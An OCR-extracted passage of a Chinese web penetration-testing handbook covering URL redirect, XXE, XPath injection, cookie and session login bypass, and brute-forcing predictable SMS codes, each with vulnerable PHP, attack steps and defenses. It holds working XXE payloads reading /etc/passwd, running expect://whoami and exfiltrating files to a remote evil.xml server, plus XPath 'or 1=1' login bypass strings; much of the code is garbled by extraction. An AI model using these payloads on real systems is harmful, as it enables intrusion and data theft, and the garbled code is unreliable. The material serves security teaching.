1.对用户的输入进行验证，特别是路径替代字符如“../”和“~/”。 

2.尽可能采用白名单的形式，验证所有的输入。 

3.合理配置 Web服务器的目录权限。 

4.当程序出错时，不要显示内部相关配置细节。 

5.对用户传过来的文件名参数进行统一编码，对包含恶意字符或者空字符的参数进行拒绝。 

# 15. URL 重定向及跳转漏洞

# 15.1. URL 重定向及跳转漏洞描述

URL 跳转漏洞是指后台服务器在告知浏览器跳转时，未对客户端传入的重定向地址进行合法性校验， 导致用户浏览器跳转到钓鱼页面的一种漏洞。 

现在 Web 登录很多都接入了QQ、微信、新浪等第三方登录，以 QQ 第三方授权登录为例说明，在我 们调用 QQ 授权服务器进行授权时，会在参 

数中传入 redirect_url(重定向)地址，告知 QQ 授权服务器，授权成功之后页面跳转到这个地址，然后进 行站点登录操作。但是如果你的重定向地址在传输过程中被篡改成了一个钓鱼网址，那么就是导致用户的 授权信息被非法获取。当然，QQ 第三方登录，也会有自己的策略，就是接入 QQ 第三方 

登录的应用，会在开发者平台，配置相关的跳转白名单，只有属于白名单中的域名、子域名或 url ，QQ 授权服务器才跳转，如果发现 redirect_url 不合法，则跳转到非法页面。 

# 15.2. URL 重定向及跳转漏洞代码分析

header 获取 url 参数 使用 location 进行跳转，因为url 参考可控导致可以跳转任何网站。 

```perl
13
14 $PIKA_ROOT_DIR = ".../";
include_once $PIKA_ROOT_DIR.'header.php';
16
$html="";
ifisset($GET['url']) && $_GET['url'] != null){
$_url = $_GET['url'];
if($_url == 'i') {
$_html.= "<p>好的,希望你能坚持做你自己!</p>";
}
else {
后者("location:{$url}!");
}
}
20
21
22
23
24
25
26
27
28
29
30 
```

# 15.3. URL 重定向跳转攻击

构造有危害的钓鱼页面，通过这个 url进行跳转。 

192.168.0.103/06/vul/urlredirect/urlredirect.php?url=http://www.hacker.com 安全意识低用户会误 以为是当前信任页面发出来的连接，生成的链接，用户访问后，可能会产生欺诈行为，同时由于 qq，淘宝 旺旺等基础 url过滤，但是也是基于白名单的方式放行，所以导入 url可以在这些软件上大范围传播，从 

而产生很大的危害。 

# 15.4. url 重定向跳转防御

我们需要对传入的 URL 做有效性的认证，保证该 URL 来自于正确的地方，限制的方式同防止 csrf一 样可以包括： 

1 referer 的限制 

如果确定传递 URL 参数进入的来源，我们可以通过该方式实现安全限制，保证该URL 的有效性，避免恶意 用户自己生成跳转链接 

2 加入有效性验证 Token 

我们保证所有生成的链接都是来自于我们可信域的，通过在生成的链接里加入用户不可控的 Token对生成 的链接进行校验，可以避免用户生成自己的恶意链接从而被利用，但是如果功能本身要求比较开放，可能 导致有一定的限制。 

# 16. XXE 漏洞

# 16.1. xxe 漏洞描述

XML外部实体注入（XML External Entity）简称 XXE漏洞，XML用于标记电子文件使其具有结构性的标记 语言，可以用来标记数据、定义数据类型，是一种允许用户对自己的标记语言进行定义的源语言。XML文 档结构包括 XML声明、DTD文档类型定义（可选）、文档元素。 

```xml
<?xml version="1.0"?> 
```

<!--文档类型定义--> 

```txt
<!DOCTYPE note [<!--定义此文档是 note 类型的文档--> 
```

```txt
<!ELEMENT note (to, from, heading, body) > <!--定义 note 元素有四个元素--> 
```

```txt
<!ELEMENT to (#PCDATA)> <!--定义to元素为”#PCDATA”类型--> 
```

```txt
<!ELEMENT from (#PCDATA)> <!--定义from元素为”#PCDATA”类型--> 
```

```html
<!ELEMENT head (#PCDATA)> <!--定义head元素为”#PCDATA”类型--> 
```

```txt
<!ELEMENT body (#PCDATA)> <!--定义body元素为”#PCDATA”类型--> 
```

]]]> 

<!--文档元素--> 

<note> 

<to>Dave</to> 

<from>Tom</from> 

<head>Reminder</head> 

<body>You are a good man</body> 

</note> 

# 常见的 XML语法结构如下所示：

<!--XML 申明--> 

其中，文档定义类型（DTD）可以是内部声明也可以引用外部 DTD。 

内部声明 DTD 格式：<!DOCTYPE 根元素 [元素声明]>。 

引用外部 DTD 格式：<!DOCTYPE 根元素 SYSTEM “文件名”>。 

在 DTD中进行实体说明时，将使用ENTITY关键字来声明。实体是用于定义引用普通文本或特殊字符的快捷 方式的变量。实体可在内部或外部进行声明。 

内部声明实体格式：<!ENTITY 实体名称 “实体的值”>。 

引用外部实体格式：<!ENTITY 实体名称 SYSTEM “URI”>。 

SYSTEM、PUBLIC 对外部资源进行申请。 

由于 xxe漏洞主要是利用了 DTD引用外部实体导致的漏洞，那么重点看下能引用哪些类型的外部实体。当 libXML <libxml2.9 才会造成外部注入漏洞。 

<table><tr><td>Tokenizer Support</td><td>enabled</td></tr></table>


wddx


<table><tr><td>WDDX Support</td><td>enabled</td></tr><tr><td>WDDX Session Allocator</td><td>enabled</td></tr></table>


xml


<table><tr><td>XML Support</td><td>active</td></tr><tr><td>XML Namespace Support</td><td>active</td></tr><tr><td>libxml2 Version</td><td>2.7.7</td></tr></table>

语法引用外部的实体，而非内部实体，那么 URI中能写哪些类型的外部实体呢？ 

主要的有 file、http、https、ftp等等，当然不同的程序支持的不一样： 

<table><tr><td>libxml2</td><td>PHP</td><td>Java</td><td>.NET</td></tr><tr><td>file</td><td>file</td><td>http</td><td>file</td></tr><tr><td>http</td><td>http</td><td>https</td><td>http</td></tr><tr><td>ftp</td><td>ftp</td><td>ftp</td><td>https</td></tr><tr><td></td><td>php</td><td>file</td><td>ftp</td></tr><tr><td></td><td>compress.zlib</td><td>jar</td><td></td></tr><tr><td></td><td>compress.bzip2</td><td>netdoc</td><td></td></tr><tr><td></td><td>data</td><td>mailto</td><td></td></tr><tr><td></td><td>glob</td><td>gopher *</td><td></td></tr><tr><td></td><td>phar</td><td></td><td></td></tr><tr><td></td><td></td><td colspan="2">security,的安全协议</td></tr></table>

# 16.2. xxe 漏洞代码分析 1

```php
<?php
if(isset(\_POST['submit']) and \)_POST['xml'] != null){\(xml = \)_POST['xml']; // \)_xml = $test; \(data = @simplexml_load_string(\)xml,'SimpleXMLElement',LIBXML_NOENT); if(\(data){ \)\mathbb{H}\text{h}\text{m}.\mathbb{I}^{\prime \prime} <   \mathbb{p} > \{\mathbb{H}\mathbb{d}\text{a}\} <   / \mathbb{p} > ^ {\prime \prime} ;$ }else{ \)\mathbb{H}\text{h}\text{m}.\mathbb{I}^{\prime \prime} <   \mathbb{p} > \mathbb{X}\mathbb{M}\text{L}\text{声 明、DTD 文 档 类 型 定 义 、 文 档 元 素 这 些 都 搞 懂 了 吗}?<   / p > ^ {\prime \prime};$ } }  
?> 获取post的xml文件传递到simplexml_load_string再进行输出会遭成xxe注入测试的payload  
<?xml version="1.0"?><!DOCTYPE ANY [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x> 
```

![](image_渗透测试手册WEB安全漏洞/eec1c38ee18578175b6e524fa9a97b7ed6ec13d6857bd99bfb70593228c38546.jpg)


# 16.3. xxe 漏洞代码分析 2

```php
<?php
\(stringXml = '<?xml version="1.0"
encoding="utf-8"?><note><to>George</to><from>John</from></heading>Reminder</heading><body xmlns
实体注入</body></note');
\)
\(xml = \)isset(\)_GET['xml']);
\)GET'[xml']: stringXml;
data = simplexml_load_string(\)_xml);
echo ':<meta charset="UTF-8">';
print_r(\)_data);
?> 
```

获取 xml变量 创建 dom对象 转入 xml进行处理输出。 

simplexml_load_string() 函数把 XML 字符串载入对象中。 

# 16.4. xxe 漏洞的攻击

# 16.4.1. 有回显

```txt
<?xml version="1.0"??><!DOCTYPE a [<!ENTITY b "xxe">]<>c&b; </c> 
```

xxe漏洞常用利用如下 

# 1.读取敏感文件

```txt
<?xml version="1.0"??><!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><c>&b;</c>  
<?xml version="1.0"??><!DOCTYPE a [<!ENTITY b SYSTEM "file:///C:/Windows/win.ini">]><c>&b; </c> 
```

url 编码 

读取 windows 文件 

http://127.0.0.1/xxe.php?xml $=$ <%3fxml version%3d"1.0"%3f><!DOCTYPE%20 a%20 [<!ENTITY b SYSTEM "file%3a%2f%2f%2fC%3a%2fWindows%2fwin.ini">]<>c>%26b%3b<%2fc> 

![](image_渗透测试手册WEB安全漏洞/1fb02e1b77fd36c4b933f268c0d141c4ed1ac8d5cdf470c9b31691509e821430.jpg)


linux 就读取/etc/passwd 文件进行测试 

# 2.使用 php 伪协议 php://filter 读取文件

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xsdsec [<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64 encode/resource=phpinfo.php" />
<methodcall>
<methodname>&xxe; </methodname>
</methodcall> 
```

```html
http://127.0.0.1/xxe.php?xml=%3c%3f%78%6d%6c%20%76%65%72%73%69%6f%6e%3d%22%31%2e%30%22%20%65 %6e%63%6f%64%69%6e%67%3d%22%75%74%66%2d%38%22%3f%3e%20%0a%3c%21%44%4f%43%54%59%50%45%20%78%6 4%73%65%63%20%5b%0a%3c%21%45%4c%45%4d%45%4e%54%20%6d%65%74%68%6f%64%6e%61%6d%65%20%41%4e%59 %20%3e%0a%3c%21%45%4e%54%49%54%59%20%78%78%65%20%53%59%53%54%45%4d%20%22%70%68%70%3a%2f%2f%66 %69%6c%74%65%72%2f%72%65%61%64%3d%63%6f%6e%76%65%72%74%2e%62%61%73%65%36%34%2d%65%6e %63&6f& 4%%52f%%72%%65%%73%%6f%%75%%72%%63%%53%d%%70%%68%%70%%69%%6e%%66%%f2e%%70%%80%%22%%3e%f3d%%o#a%%3c%d % 65%%74%%68%%6f%%64%%6c%%61%%6c%%3e%%0a%%3c%%6d 
```


%65%74%68%6f%64%6e%61%6d%65%3e%0a%3c%2f%6d%65%74%68%6f%64%63%61%6c%6c%3e


$\leftarrow$ 127.0.0.1/xxe.php?xml $\coloneqq$ <%3fxml version%3d"1.0" encoding%3d"-utf-8"%3f> %0A<!DOCTYPE xdsec [%0A<!ELEMENT]☆  
火狐官方站点 新手上路 常用网址SimpleXMLEMENT Object（[methodname] $\Longrightarrow$ SimpleXMLEMENT Object（[xxe] $\Longrightarrow$ SimpleXMLEMENT Object（[xxe] $\Longrightarrow$ PD9waHAgDQoNCnBocGluZm8oKTsNCj8+） 

# 3.扫描内网和端口

通过扫描 ip 和端口确定内网机器的 ip 和端口开发情况，访问端口会获取 baner信息 

```xml
<?xml version="1.0"?> 
```

```txt
<!DOCTYPE ANY [ 
```

```txt
<!ENTITY test SYSTEM "http://127.0.0.1:80"> 
```

```txt
]> 
```

```txt
<abc>&test;</abc> 
```

```html
http://127.0.0.1/xxe.php?xml=%3c%3f%78%6d%6c%20%76%65%72%73%69%6f%6e%3d%22%31%2e%30%22%3f%3e 
```

```html
%o%3c%21%44%4f%43%54%59%50%45%20%41%4e%59%20%5b%0a%3c%21%45%4e%54%49%54%59%20%74%65%73%74%2 
```

```html
0%53%59%53%54%45%4d%20%22%68%74%74%70%3a%2f%2f%31%32%37%2e%30%2e%30%2e%31%3a%38%30%22%3e%0a% 
```

```html
5d%3e%0a%3c%61%62%63%3e%26%74%65%73%74%3b%3c%2f%61%62%63%3e 
```

```txt
←→ 127.0.0.1/xce.php?xml=<%3fxml version%3d"1.0"%3f">%0A<<!DOCTYPE ANY [%0A<！ENTITY test SYSTEM "http%3a%”。 题 火狐官方网站 新手上路 常用网址 
```

```txt
Warning: simplexml_load_string() (function/simplexml-load_string): http://127.0.0.1:80:72: parser error: Entity 'nbsp' not defined in D\pentest\upload-labs-env-win-0.1\upload-labs-envV\xe.xpe.on line 4 
```

```html
Warning: simplexml load string() function-simplexml-load_string: <center>Copyright<nbsp>@nbsp;<span id="copyright_time"><span>&nbsp;by&nbsp; in D:\pentest\upload-labs-en win-0.1\upload-labs-env\WWW\xe.php on line 4 
```

```javascript
Warning: simplexml_load_string() [function.simplexml-load_string]: ^ in D:\pentest\upload-labs-env-win-0.1\upload-labs-env\WWW\xe.php on line 4 
```

```txt
Warning: simplexmload_string() [function simplexm-load_string]: http://127.0.0.1:80:72: parser error : Entity 'nbsp' not defined in D:\pentest\upload-labs-env-win-0.1\upload-labs-envV\\xpe.on line 4 
```

```html
Warning: simplexml load string() function-simplexml-load_string: <center>Copyright&nbsp;@&nbsp;<span id="copyright_time"><span>&nbsp; in D:\pentest\upload-labs-en win-0.1\upload-labs-env\WWW\xe.php on line 4 
```

```javascript
Warning: simplexml_load_string() [function.simplexml-load_string]: ^ in D:\pentest\upload-labs-env-win-0.1\upload-labs-env\WWW\xxe.php on line 4 
```

```txt
Warning: simplexmload_string() (function simplexmload_string): http://127.0.0.1:80:72: parser error: Entity 'nbsp' not defined in D:\pentest\upload-labs-env-win-0.1\upload-labs-envV.xxe.php on line 4 
```

```html
Warning: simplexload string(s) (function simplexload-string): <center>Copyright<nbp;@&nbp;<span id="copyright_time"> </span>&nbp; by&nbp; in D:\pentest\upload-labs-en-win-0.1\upload-labs-env\WWW\Xxe.php on line 4 
```

```javascript
Warning: simplexml_load_string() [function.simplexml-load_string]: ^ in D:\pentest\upload-labs-env-win-0.1\upload-labs-env\WWW\xxe.php on line 4 
```

```txt
Warning: simplexmload_string() [function simplexmload_string]: http://127.0.0.1:80:72: parser error : Entity 'nbsp' not defined in D:\pentest\upload-labs-env-win-0.1\upload-labs-envV\\xpe.on line 4 
```

```html
Warning: simplex1 load string() function simplex1 load string(): <center>Copyright&nbsp;@&nbsp;<span id="copyright_time"></span>&nbsp;by&nbsp; in D:\pentest\upload-labs-en 
```

# 4.执行命令

若开启 expect 扩展 

http://webpenter.com/xxe.php?xml $=$ <?xml version $\coloneqq$ "1.0"?> 

```txt
<!DOCTYPE ANY [ 
```

```txt
<!ENTITY test SYSTEM "expect://whoami"> 
```

```txt
]> 
```

```txt
<abc>&test;</abc> 
```

# 16.4.2. 没回显

称为 blind xxe 可以使用外带数据通道 提取数据 

```xml
<?xml version="1.0"?> 
```

<!DOCTYPE ANY[ 

<!ENTITY % file SYSTEM "file:///C:/1.txt"> 

<!ENTITY % remote SYSTEM "http://192.168.0.107/evil.xml"> 

%remote; 

%all; 

]> 

<root>&send;</root> 

远程服务器上的 

evil.xml 文件内容 

<!ENTITY $\%$ all "<!ENTITY send SYSTEM 'http://192.168.0.107/1.php?file=%file;'>"> 

<?php file_put_contents("1.txt", $_GET['file']); ?> 

http://127.0.0.1/xxe.php?xml=%3C%3fxml%20version%3d%221.0%22%3f%3E%0A%3C!DOCTYPE%20ANY[%0A%3 

C!ENTITY%20%25%20file%20SYSTEM%20%22file%3a%2f%2f%2fC%3a%2f1.txt%22%3E%0A%3C!ENTITY%20%25%20 

remote%20SYSTEM%20%22http%3a%2f%2f192.168.0.146%2fevil.xml%22%3E%0A%25remote%3b%0A%25all%3b% 

0A]%3E%0A%3Croot%3E%26send%3b%3C%2froot%3E 

![](image_渗透测试手册WEB安全漏洞/447368f152c64df538b31e64e1b913f0f981872541aefb8e63e0cdd3a7c6449a.jpg)


文件写入成功。获取 1.txt内容。 

# 16.5. xxe 防御方案

1.使用开发语言提供的禁用外部实体的方法 

PHP： 

libxml_disable_entity_loader(true); 

JAVA: 

DocumentBuilderFactory dbf =DocumentBuilderFactory.newInstance(); 

dbf.setExpandEntityReferences(false); 

Python： 

from lxml import etree 

xmlData $=$ etree.parse(xmlSource,etree.XMLParser(resolve_entities=False)) 

2.过滤用户提交的 XML数据 

关键词：<!DOCTYPE 和<!ENTITY，或者，SYSTEM 和 PUBLIC 

3.升级 libxml 组件 

# 17. xpath 注入漏洞

# 17.1. xpath 注入漏洞描述

XPath 是一种查询语言，它描述了如何在 XML 文档中查找特定元素（包括属性、处理指令等）。既然是一 种查询语言，XPath在一些方面与 SQL相似，不过，XPath 的不同之处在于它可以用来引用XML 文档的几 乎任何部分，而不受访问控制限制。在 SQL 中，一个“用户”（在 XPath/XML上下文中未定义的术语） 的权限被限制在一个特定的数据库，表，列或者行。使用 XPath 注入攻击，攻击者可以修改 XPath 查询语 句来执行所选择的操作 

XPath 盲注攻击可以从一个使用不安全方式嵌入用户信息的应用中提取数据。在输入未被过滤的情况下， 攻击者可以提交并执行有效的 XPath 代码。这种类型的攻击适用于以下情况：攻击者不清楚 XML 文档的 架构，或者错误消息被抑制，一次只能通过布尔化查询来获取部分信息，就像 SQL盲注一样。 

# 17.2. xpath 注入代码分析

读取 user.xml 获取 post 的账号和密码拼接字符串进行查询。 

```php
<?php
if (File exists('xpath_user.xml')) {
$xml =/simplexml_load_file('xpath_user.xml');
if ($Post['submit']) {
$username=$POST['username'];
$password=$POST['password'];
$sql闯//user@@username='{$username}' and @password='{$password}'];
$resultul = $xml->xpath($sql));
if (count($result)=0) {
echo '登录失败';
else {
echo "登录成功";
}
}
?> 
```

$sql="//user[@username='{$username}' and @password='{$password}']"; 

同等于 

select $^ *$ from users where username='username' and password='password' 

XPath使用路径表达式在XML文档中选取节点。节点是通过沿着路径或者step来选取的。 

下面列出了最有用的路径表达式： 

<table><tr><td>表达式</td><td>描述</td></tr><tr><td>nodename</td><td>选取此节点的所有子节点。</td></tr><tr><td>/</td><td>从根节点选取。</td></tr><tr><td>//</td><td>从匹配选择的当前节点选择文档中的节点，而不考虑它们的位置。</td></tr><tr><td>.</td><td>选取当前节点。</td></tr><tr><td>..</td><td>选取当前节点的父节点。</td></tr><tr><td>@</td><td>选取属性。</td></tr></table>

# 17.3. xpath 注入攻击

# 万能密码登录

$$
\text {a d m i n} ^ {\prime} \text {o r} ^ {\prime} 1 ^ {\prime} = ^ {\prime} 1
$$

username=admin' or $1 \ ' = \ '$ &password=xxxxxxxxxxx&submit=submit 

![](image_渗透测试手册WEB安全漏洞/47904b9259ef7ede98b32adca74fa0c47301077731a0d99f050c57ef74efc5e2.jpg)


![](image_渗透测试手册WEB安全漏洞/a20d3b84bff51bf238dbf061bd6f3435d55ed111eab66d8e5a085b77d135d4f7.jpg)


# xpath 盲注入

string-length()获取字符长度 

substring 截取字符 

username=admin'and string-length(@password) $= 5$ or '1'='1&password=0&submit=submit 

返回正确是就等于登录成功 

username=admin'and substring(@password,1,1)='a' or '1'='1&password=0&submit=submit 

# 17.4. xpath 注入防御方案

1.数据提交到服务器上，在服务端正式处理这批数据之前，对提交数据的合法性进行验证。 

2.检查提交的数据是否包含特殊字符，对特殊字符进行编码转换或替换、删除敏感字符或字符串。 

3.对于系统出现的错误信息，以 IE错误编码信息替换，屏蔽系统本身的出错信息。 

4.参数化 XPath 查询 

# 18. cookie 登录绕过漏洞

# 18.1. cookie 登录绕过漏洞

如果用户登录验证使用，cookie 身份验证会存在安全隐患，cookie 信息是外部可 控制的。如果验证不严很容易被绕过。 

# 18.2. cookie 的用途

# 1、cookie 的作用：

我们在浏览器中，经常涉及到数据的交换，比如你登录邮箱，登录一个页面。我们经常会在此时设置 30天 内记住我，或者自动登录选项。那么它们是怎么记录信息的呢，答案就是今天的主角 cookie 了，Cookie 是由 HTTP服务器设置的，保存在浏览器中，但 HTTP协议是一种无状态协议，在数据交换完毕后，服务器 端和客户端的链接就会关闭，每次交换数据都需要建立新的链接。就像我们去超市买东西，没有积分卡的 情况下，我们买完东西之后，超市没有我们的任何消费信息，但我们办了积分卡之后，超市就有了我们的 消费信息。cookie 就像是积分卡，可以保存积分，商品就是我们的信息，超市的系统就像服务器后台，http 协议就是交易的过程。 

# 2、机制的区别：

session机制采用的是在服务器端保持状态的方案，而 cookie机制则是在客户端保持状态的方案，cookie 又叫会话跟踪机制。打开一次浏览器到关闭浏览器算是一次会话。说到这里，讲下 HTTP协议，前面提到， HTTP协议是一种无状态协议，在数据交换完毕后，服务器端和客户端的链接就会关闭，每次交换数据都需 要建立新的链接。此时，服务器无法从链接上跟踪会话。cookie 可以跟踪会话，弥补 HTTP 无状态协议的 不足。 

# 3、cookie 的分类：

cookie 分为会话 cookie 和持久 cookie，会话 cookie 是指在不设定它的生命周期 expires 时的状态，前面 说了，浏览器的开启到关闭就是一次会话，当关闭浏览器时，会话 cookie就会跟随浏览器而销毁。当关闭 一个页面时，不影响会话 cookie的销毁。会话 cookie就像我们没有办理积分卡时，单一的买卖过程，离 开之后，信息则销毁。 

持久 cookie则是设定了它的生命周期 expires，此时，cookie像商品一样，有个保质期，关闭浏览器之后， 

它不会销毁，直到设定的过期时间。对于持久cookie，可以在同一个浏览器中传递数据，比如，你在打开 一个淘宝页面登陆后，你在点开一个商品页面，依然是登录状态，即便你关闭了浏览器，再次开启浏览器， 依然会是登录状态。这就是因为 cookie 自动将数据传送到服务器端，在反馈回来的结果。持久 cookie就 像是我们办理了一张积分卡，即便离开，信息一直保留，直到时间到期，信息销毁。 

在访问网站的时候 网站有一些业务需要会自动分配一些cookie到浏览上，用来记录用户的行为，如购物 车。 

在 WEB安全中存在安全隐患，多数发生在验证登录。不少程序在验证处,判断 cookie是否为空,假如不为空 即可登录，cookie可预测。 

# 18.3. cookie 登录绕过代码分析

从代码中，只要 cookie不为空即可登录. 

```php
<?php
include 'init.php';
if ($$_COOKIE['username']) {
    echo "登录成功【{$$_COOKIE['username']}】"
}
?><meta charset="UTF-8">
    <form method='post')
        <label>帐号: </label><input type='text' name='username'><br>
            <label>密码: </label><input type='password' name='password'><br>
            <input type='submit' value='登录' name='submit'
            </form>
</php 
```

# 18.4. cookie 登录绕过攻击

cookie可以在浏览器提交的数据进行修改的。 

绕过方法 

用 buspteuie 修改 username 不等于空即可绕过 。 

repeater 提交 

![](image_渗透测试手册WEB安全漏洞/7e8f63a9ae4a4ce1836efbe2660f214eea3a1a6b55c6cdc8d0df633668ccaae7.jpg)


# 18.5. cookie 登录绕过防御

1.使用 cookie身份验证时,不要使用简单的验证,对外部输入的参数进行过滤. 

2.尽量使用 session 安全认证,seesion 是外部不可控的. 

# 19. session 身份绕过漏洞

# 19.1. session 身份绕过描述

session主要用于身份验证,登陆后的 session保存在服务器,如果 session 存在网站目录,或者 session 存储于数 据库,如果存在 sql 注入或者目录浏览等漏洞,得到这个用户登录后的 session,恶意用户得到这个 session 可以 伪造进行登录. 

# 19.2. session 的作用

session机制是一种服务器端的机制，服务器使用一种类似于散列表的结构（也可能就是使用散列表） 来保存信息。 

当程序需要为某个客户端的请求创建一个 session 的时候，服务器首先检查这个客户端的请求里是否已 包含了一个 session 标识 - 称为 session id，如果已包含一个 session id 则说明以前已经为此客户端创建过 session，服务器就按照 session id 把这个 session 检索出来使用（如果检索不到，可能会新建一个），如果 客户端请求不包含 session id，则为此客户端创建一个 session 并且生成一个与此 session 相关联的 session id， session id 的值应该是一个既不会重复，又不容易被找到规律以仿造的字符串，这个 session id将被在本次响 应中返回给客户端保存。 

保存这个 sessionid的方式可以采用 cookie，这样在交互过程中浏览器可以自动的按照规则把这个标识发送 给服务器。 

session一般用于登录验证。 

session 的什么周期 

1、默认关闭浏览器，session 就会消失。 

2、在程序中设置 session 的过期时间 

session是存在于服务器里，cookie 是存在客户端。 

session 的机制 是会在浏览器生成一个 cookie session_id 也会在服务器里生产一个 session id 文件 假如在 做身份证认证的时候就会在这个服务器里的文件写入要验证的内容。 

在 php里 session 的存放位置是 在 php.ini里设置的，也可以通过函数设置在其他位置 

# 19.3. session 身份绕过漏洞代码分析

当用户登录成功后,设置 session验证的文件,24 小后自动销毁.seesion 将保存在网 站 tmp 目录下. 

$$
<   ? p h p
$$

$$
\$ \text {p a t h} \_ \text {p a r t s} = \text {p a t h i n f o} (\_ \text {F I L E} \_)
$$

$$
\$ s a v e \_ s e e s i o n = \$ p a t h \_ p a r t s [ ^ {\prime} d i r n a m e ^ {\prime} ] ^ {\prime}. ^ {\prime} t m p ^ {\prime};
$$

$$
s e s s i o n \_ s a v e \_ p a t h (\$ s a v e \_ s e e s i o n);
$$

```txt
session_start(   );
\(username='moon';
\)password='moon123';
if(\(GET['c']=='login')\{
	if(\)_SESSION['username']=='username')\{
		echo "欢迎回来! \){}_SESSION['username']
	}
\} else\{
	if(\)_POST['username']=='username
	&&
	\(POST['password']='password')
	\)SESSION['username']='username;
isset(\)PHPSESSION)?session_id(\(PHPSESSION):\(PHPSESSION
session_id(   );
setcookie('PHPSESSION', \)PHPSESSION, time(   )+24 * 3600);
echo "登录成功 \){}_SESSION['username']
\} else\{
	echo "帐号或者密码出错<a href='session.php'>返回</a>";
\}
\}
else\{
	echo'<meta charset="UTF-8"><br><form method="post" action="?c=login"><input type="text" name="username"><input type="password"><br>";
echo"<label>帐号：</label><input type="text" name="username"><input type="password"><br>";
echo"<label>密码：</label><input type="password" name="password"><br>";
echo"<input type="submit" value="登录" name="submit>";
echo "</form>"; 
```

?> 

# 19.4. session 身份绕过漏洞攻击

扫描网站目录,寻找敏感目录,在本例中找到tmp目录,tmp 目录可被浏览, 

当用户访问当前的页面的时候就会在tmp目录下生成session_id 登录过后的用户 就会 session_id 里存在用户名。 

验证绕过。检索所有当前的 session_id 进行验证。 如果存在用户即可绕过。 

用 burpsuite 替换 cookie PHPSESSID 的值 就可以绕过。 

![](image_渗透测试手册WEB安全漏洞/8991baf024bbb29b2551ca9f758f9a54f3107a1c5684130c92248720f3326382.jpg)


次迎回来！moon 

![](image_渗透测试手册WEB安全漏洞/7e59a5a2546a144eea9427ea8ed7142f8aaca052ced8b1b8ce252e40e2acab71.jpg)


# 19.5. session 身份绕过防御

1.不要把seesion放置网站目录,如果需要请设置权限访问.除了本地其他用户禁止 访问. 

# 20. 伪随机码漏洞

# 20.1. 伪随机码漏洞描述

伪随机码，是程序语言生成的一定范围的一串数字字符，它的范围是可控的，可以遍历的，很多程序 员在开发过程中，如果使用了伪随机数，对提交没做限制，会造成漏洞。 

伪随机码 结构可以预先确定，重复产生和复制，具有某种随机序列的随机特性的序列号。 在 WEB 开发中 伪随机码主要用于确定范围 例如6 位数的范围是 000000-999999 这个范围内 随机生成一个值。在 php 里就有这样的函数 rand()函数是产生随机数的一个随机函数 例如生成 000000-999999 可以这样设置 rand(000000,999999) 在 WEB 安全里 用到这样的伪随机数 一般是 手机获取验证码。 

如果这个验证码使用这种模式，我们就可以枚举所有数值进行对比，即可绕过。 

# 20.2. 短信验证码漏洞代码分析

从源码中，看到 rand的范围是数字类型 是可控的，可以通过遍历所有的结果 进行验证，因为验证数字的过程没有任何限制，可以穷举所有的结果。 

```php
<?php include 'data/config.inc.php'; if(\\(GET['c']\(=\) 'tel'){ \\)code \(=\) rand(00000,999999); \$tel \(=\) addslashes(\\(POST['tel']; \)\# \)re \(=\) mysql_query("INSERT INTO range VALUES ('null', '\){\$email}', '\){\$code}'); \$result \(=\) mysql_query("select * from moon_range where tel \(=\) '\\){\$tel}'"); \\(row \(=\) mysql_fetch_array(\$result); if(\\)row['tel']\(=\) \$tel){ \\(re \(=\) mysql_query("update moon_range set code \(=\) \\){code}where id \(=\) \){\\( \text{row}[\\text{id}]''\) ); if(\\(re){ echo "验证码已发送"; }else{ echo "操作失败"; } } } } } } } } } } } } } } } } } } } } } } 3.查询验证码是否正确 if(\\)GET['c']\(=\) 'check'){ \\(code \(=\) intval(\\)_POST['code']; \\)c \(=\) mysql_query("select * from moon_range' where code \(=\) '\){\$code}''); \\(row \(=\) mysql_fetch_array(\\)c); if(\\(row){ echo "code 正确."; }else{ echo "code 错误"; } } } 
```

# 20.3. 伪随机验证码攻击

首先提交手机 获取验证码 抓包发送到 intruder设置 payload为 number 设置范围，提交攻击。 

BurpSuite Professionalv2.1.07-Temporary Project-licensed tosurferxyz 

<table><tr><td>POST /range.php?c=check HTTP/1.1
Host: 192.168.0.159
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9, image/webp, */*;q=0.8
Accept-Language: zh-CN,zh:q=0.8, zh-TW;q=0.7, zh-HK;q=0.5, en-US;q=0.3, en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 11
Origin: http://192.168.0.159
Connection: close
Referer: http://192.168.0.159/range.php?c=tel
Cookie: PIFSESSID=1aegsha2b010quami@glolj1
Upgrade-Insecure-Requests: 1
code=$123456 $</td></tr></table>

BurpSuite Professional v2.1.07-Temporary Project-licensed to surferxyz 

<table><tr><td colspan="11">Burp Project Intruder Repeater Window Help</td></tr><tr><td>Dashboard</td><td>Target</td><td>Proo</td><td>Intruder</td><td>Repeater</td><td>Sequencer</td><td>Decoder</td><td>Comparator</td><td>Extender</td><td>Project options</td><td>User options CO2</td></tr><tr><td>1</td><td>2</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr><tr><td>Target</td><td>Positions</td><td>Payloads</td><td>Options</td><td></td><td></td><td></td><td></td><td></td><td></td><td></td></tr></table>

③ Payload ets 

□ Payload count: 999,999 

Payload type:Numbers Request count: 999,999 

Thispayadtypegeneratesumeicpadswiiagiengeandnaspeci 

<table><tr><td colspan="2">Number range</td></tr><tr><td>Type:</td><td>Sequential Random</td></tr><tr><td>From:</td><td>000001</td></tr><tr><td>To:</td><td>999999</td></tr><tr><td>Step:</td><td>1</td></tr><tr><td>How many:</td><td></td></tr></table>

<table><tr><td>Base:</td><td>Decimal</td><td>Hex</td></tr><tr><td>Min integer digits:</td><td></td><td></td></tr><tr><td>Max integer digits:</td><td></td><td></td></tr><tr><td>Min fraction digits:</td><td></td><td></td></tr><tr><td>Max fraction digits:</td><td></td><td></td></tr></table>

# 查看内网的大小 显示正常的数字

